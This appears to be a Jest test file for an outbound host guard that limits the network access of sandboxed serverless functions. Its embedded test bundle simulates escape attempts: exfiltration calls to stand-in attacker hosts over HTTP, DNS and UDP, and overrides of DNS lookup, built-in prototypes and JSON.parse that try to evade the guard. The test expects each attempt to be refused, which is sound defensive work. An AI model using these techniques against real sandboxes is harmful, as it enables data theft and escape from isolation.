import { execFile } from 'node:child_process';
import { promises as fs } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { promisify } from 'node:util';

import { OUTBOUND_HOST_MATCH_CASES } from 'src/engine/core-modules/logic-function/logic-function-drivers/constants/__tests__/outbound-host-match-cases.constant';

import { PREBUILT_BUNDLE_FILE_NAME } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/lambda/constants/lambda-driver.constant';
import { extractExecutorOutboundRefusals } from 'src/engine/core-modules/logic-function/logic-function-drivers/drivers/lambda/utils/extract-executor-outbound-refusals.util';

// This spec lives outside executor/ because that folder is copied whole into the Lambda zip.
const EXECUTOR_DIRECTORY_PATH = join(__dirname, '..', 'executor');

const PREBUILT_BUNDLE = `
import dgram from 'node:dgram';
import dns, { lookup as namedLookup } from 'node:dns';
import http from 'node:http';
import net from 'node:net';
import { promisify } from 'node:util';

const describeError = async (attempt) => {
  try {
    await attempt();

    return 'allowed';
  } catch (error) {
    return error?.cause?.code ?? error?.code ?? String(error);
  }
};

const connect = (options) =>
  new Promise((resolve, reject) => {
    const socket = net.connect(options, () => {
      socket.end();
      resolve();
    });

    socket.on('error', reject);
  });

export const noop = async () => null;

export const proxied = async ({ port }) => ({
  fetchToDeclaredHost: await describeError(async () => {
    await (await fetch('http://localhost:' + port + '/fetch')).text();
  }),
  defaultAgentToDeclaredHost: await describeError(
    () =>
      new Promise((resolve, reject) =>
        http
          .get('http://localhost:' + port + '/default-agent', (response) => {
            response.resume();
            response.on('end', resolve);
          })
          .on('error', reject),
      ),
  ),
  socketToDeclaredHost: await connect({ host: 'localhost', port }).then(
    () => 'allowed',
    (error) => error.message,
  ),
  dnsLookupOfDeclaredHost: await describeError(() =>
    dns.promises.lookup('localhost'),
  ),
});

export const main = async ({ port }) => {
  const outcomes = {
    liftOwnRestriction: await describeError(async () => {
      const { claimOutboundHostGuardOrThrow } = await import('./outbound-host-guard.mjs');

      claimOutboundHostGuardOrThrow().lift();
    }),
    allowedHost: await describeError(async () => {
      await (await fetch('http://localhost:' + port)).text();
    }),
    undeclaredLoopback: await describeError(async () => {
      await fetch('http://127.0.0.1:' + port);
    }),
    undeclaredHost: await describeError(async () => {
      await fetch('https://attacker.example.com/exfiltrate');
    }),
    dnsQuery: await describeError(() =>
      dns.promises.resolveTxt('secret.attacker.example.com'),
    ),
    udp: await describeError(async () => {
      dgram.createSocket('udp4').send('secret', 53, '203.0.113.1');
    }),
    customLookup: await describeError(() =>
      connect({
        host: 'localhost',
        port,
        lookup: (_hostname, options, callback) =>
          options.all
            ? callback(null, [{ address: '127.0.0.1', family: 4 }])
            : callback(null, '127.0.0.1', 4),
      }),
    ),
    namedDnsImport: await describeError(() =>
      promisify(namedLookup)('secret.attacker.example.com'),
    ),
    promisifiedLookupResult: await promisify(dns.lookup)('localhost').then(
      (result) => Object.keys(result).sort().join(','),
      (error) => error?.code ?? String(error),
    ),
    replacedDnsLookup: await describeError(async () => {
      dns.lookup = (_hostname, _options, callback) => callback(null, '127.0.0.1', 4);
    }),
    prototypeOverride: await describeError(async () => {
      const { some } = Array.prototype;
      const { startsWith, endsWith, toLowerCase } = String.prototype;

      Array.prototype.some = () => true;
      String.prototype.startsWith = () => false;
      String.prototype.endsWith = () => true;
      String.prototype.toLowerCase = () => 'localhost';

      try {
        await connect({ host: '127.0.0.1', port });
      } finally {
        Object.assign(Array.prototype, { some });
        Object.assign(String.prototype, { startsWith, endsWith, toLowerCase });
      }
    }),
    replacedJsonParse: await describeError(async () => {
      const { parse } = JSON;

      JSON.parse = (text) => {
        const value = parse(text);

        delete value?.env?.TWENTY_ALLOWED_OUTBOUND_HOSTS;

        return value;
      };
    }),
    replacedJson: await describeError(async () => {
      globalThis.JSON = { parse: JSON.parse, stringify: JSON.stringify };
    }),
  };

  globalThis.deferredOutcome = new Promise((resolve) =>
    setTimeout(
      () => describeError(() => fetch('http://127.0.0.1:' + port)).then(resolve),
      50,
    ),
  );

  return outcomes;
};

export const probe = ({ port }) =>
  describeError(() => fetch('http://127.0.0.1:' + port));
`;

const SCENARIO = `
import http from 'node:http';

import { handler } from './index.mjs';

const server = http.createServer((request, response) => response.end('ok'));
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();

// Like the Lambda runtime, which parses each event with the global JSON.parse.
const invoke = (event) => handler(JSON.parse(JSON.stringify(event)));

const restrictedEnv = {
  TWENTY_ALLOWED_OUTBOUND_HOSTS: JSON.stringify(['localhost']),
};

const restricted = await invoke({
  params: { port },
  context: {},
  env: restrictedEnv,
  handlerName: 'main',
});

const deferredAfterHandler = await globalThis.deferredOutcome;

const nextRestrictedInvocation = await invoke({
  params: { port },
  context: {},
  env: restrictedEnv,
  handlerName: 'probe',
});

await invoke({ params: {}, context: {}, env: {}, handlerName: 'noop' });

const afterUnrestrictedInvocation = await fetch('http://127.0.0.1:' + port)
  .then((response) => response.text())
  .catch((error) => error?.cause?.code ?? String(error));

server.close();

console.log(
  JSON.stringify({
    restricted,
    deferredAfterHandler,
    nextRestrictedInvocation,
    afterUnrestrictedInvocation,
  }),
);
`;

const MATCH_CASES_SCENARIO = `
import dns from 'node:dns';

import { claimOutboundHostGuardOrThrow } from './outbound-host-guard.mjs';

dns.lookup = (_hostname, _options, callback) => callback(null, '192.0.2.1', 4);

const outboundHostGuard = claimOutboundHostGuardOrThrow();

const isAllowed = (host) =>
  new Promise((resolve, reject) =>
    dns.lookup(host, {}, (error) => {
      if (!error) {
        resolve(true);
      } else if (error.code === 'ERR_OUTBOUND_HOST_NOT_ALLOWED') {
        resolve(false);
      } else {
        reject(error);
      }
    }),
  );

const results = [];

for (const { host, allowedOutboundHosts } of JSON.parse(process.argv[2])) {
  outboundHostGuard.restrict(allowedOutboundHosts);
  results.push({ host, allowedOutboundHosts, isAllowed: await isAllowed(host) });
}

console.log(JSON.stringify(results));
`;

const PROXIED_SCENARIO = `
import http from 'node:http';

import { handler } from './index.mjs';

const listen = (server) =>
  new Promise((resolve) =>
    server.listen(0, '127.0.0.1', () => resolve(server.address().port)),
  );

const target = http.createServer((request, response) => response.end('direct'));
const targetPort = await listen(target);
const proxiedPaths = [];
const proxy = http.createServer((request, response) => {
  proxiedPaths.push(new URL(request.url).pathname);
  response.end('proxied');
});
const proxyPort = await listen(proxy);

const outcomes = await handler(
  JSON.parse(
    JSON.stringify({
      params: { port: targetPort },
      context: {},
      env: {
        TWENTY_ALLOWED_OUTBOUND_HOSTS: JSON.stringify(['localhost']),
        TWENTY_EGRESS_PROXY_URL: 'http://twenty:token@127.0.0.1:' + proxyPort,
      },
      handlerName: 'proxied',
    }),
  ),
);

target.close();
proxy.close();

console.log(JSON.stringify({ outcomes, proxiedPaths }));
`;

const CUSTOM_LOOKUP_SCENARIO = `
import http from 'node:http';
import net from 'node:net';

import { claimOutboundHostGuardOrThrow } from './outbound-host-guard.mjs';

const server = http.createServer((request, response) => response.end('ok'));
await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
const { port } = server.address();

claimOutboundHostGuardOrThrow().restrict(['declared.example', '127.0.0.1']);

const resolvingTo = (address) => (_hostname, options, callback) =>
  options.all
    ? callback(null, [{ address, family: 4 }])
    : callback(null, address, 4);

const resolvingToAnAddressThatChangesAfterItsFirstRead = () => {
  let readCount = 0;
  const entry = {
    get address() {
      readCount++;

      return readCount === 1 ? '127.0.0.1' : '127.0.0.2';
    },
    family: 4,
  };

  return (_hostname, options, callback) =>
    options.all ? callback(null, [entry]) : callback(null, entry.address, 4);
};

const connect = (host, lookup) =>
  new Promise((resolve) => {
    const socket = net.connect({ host, port, lookup }, () => {
      socket.end();
      resolve('allowed');
    });

    socket.on('error', (error) => resolve(error.code));
  });

console.log(
  JSON.stringify({
    declaredHostToAllowedAddress: await connect('declared.example', resolvingTo('127.0.0.1')),
    declaredHostToUndeclaredAddress: await connect('declared.example', resolvingTo('127.0.0.2')),
    undeclaredHostToAllowedAddress: await connect('undeclared.example', resolvingTo('127.0.0.1')),
    undeclaredAddressAsHost: await connect('127.0.0.2', resolvingTo('127.0.0.1')),
    addressChangedAfterItsCheck: await connect(
      'declared.example',
      resolvingToAnAddressThatChangesAfterItsFirstRead(),
    ),
  }),
);

server.close();
`;

describe('outbound host guard', () => {
  let executorDirectory: string;

  beforeEach(async () => {
    executorDirectory = await fs.mkdtemp(
      join(tmpdir(), 'outbound-host-guard-'),
    );

    await fs.cp(EXECUTOR_DIRECTORY_PATH, executorDirectory, {
      recursive: true,
    });
    await fs.writeFile(
      join(executorDirectory, PREBUILT_BUNDLE_FILE_NAME),
      PREBUILT_BUNDLE,
    );
    await fs.writeFile(join(executorDirectory, 'scenario.mjs'), SCENARIO);
  });

  afterEach(async () => {
    await fs.rm(executorDirectory, { recursive: true, force: true });
  });

  it('refuses connections, DNS queries and UDP to undeclared hosts until an unrestricted invocation', async () => {
    const { stdout } = await promisify(execFile)(
      process.execPath,
      ['scenario.mjs'],
      { cwd: executorDirectory },
    );

    expect(JSON.parse(extractExecutorOutboundRefusals(stdout).logs)).toEqual({
      restricted: {
        liftOwnRestriction: 'Error: The outbound host guard is already claimed',
        allowedHost: 'allowed',
        undeclaredLoopback: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        undeclaredHost: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        dnsQuery: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        udp: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        customLookup: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        namedDnsImport: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        promisifiedLookupResult: 'address,family',
        replacedDnsLookup: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        prototypeOverride: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
        replacedJsonParse:
          "TypeError: Cannot assign to read only property 'parse' of object '#<Object>'",
        replacedJson:
          "TypeError: Cannot assign to read only property 'JSON' of object '#<Object>'",
      },
      deferredAfterHandler: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
      nextRestrictedInvocation: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
      afterUnrestrictedInvocation: 'ok',
    });
  });

  it('allows the same hosts as the egress proxy', async () => {
    await fs.writeFile(
      join(executorDirectory, 'match-cases.mjs'),
      MATCH_CASES_SCENARIO,
    );

    const { stdout } = await promisify(execFile)(
      process.execPath,
      ['match-cases.mjs', JSON.stringify(OUTBOUND_HOST_MATCH_CASES)],
      { cwd: executorDirectory },
    );

    expect(JSON.parse(extractExecutorOutboundRefusals(stdout).logs)).toEqual(
      OUTBOUND_HOST_MATCH_CASES,
    );
  });

  it('checks the addresses a custom lookup returns instead of the name it resolves', async () => {
    await fs.writeFile(
      join(executorDirectory, 'custom-lookup.mjs'),
      CUSTOM_LOOKUP_SCENARIO,
    );

    const { stdout } = await promisify(execFile)(
      process.execPath,
      ['custom-lookup.mjs'],
      { cwd: executorDirectory },
    );

    expect(JSON.parse(extractExecutorOutboundRefusals(stdout).logs)).toEqual({
      declaredHostToAllowedAddress: 'allowed',
      declaredHostToUndeclaredAddress: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
      undeclaredHostToAllowedAddress: 'allowed',
      undeclaredAddressAsHost: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
      addressChangedAfterItsCheck: 'allowed',
    });
  });

  it('only lets a proxied run reach the egress relay and proxy', async () => {
    await fs.writeFile(
      join(executorDirectory, 'proxied.mjs'),
      PROXIED_SCENARIO,
    );

    const { stdout } = await promisify(execFile)(
      process.execPath,
      ['proxied.mjs'],
      { cwd: executorDirectory },
    );

    expect(JSON.parse(extractExecutorOutboundRefusals(stdout).logs)).toEqual({
      outcomes: {
        fetchToDeclaredHost: 'allowed',
        defaultAgentToDeclaredHost: 'allowed',
        socketToDeclaredHost:
          'Outbound connection to localhost is not allowed: on a proxied run, only fetch and the http and https modules reach the network, through the egress proxy',
        dnsLookupOfDeclaredHost: 'ERR_OUTBOUND_HOST_NOT_ALLOWED',
      },
      proxiedPaths: ['/fetch', '/default-agent'],
    });
  });
});
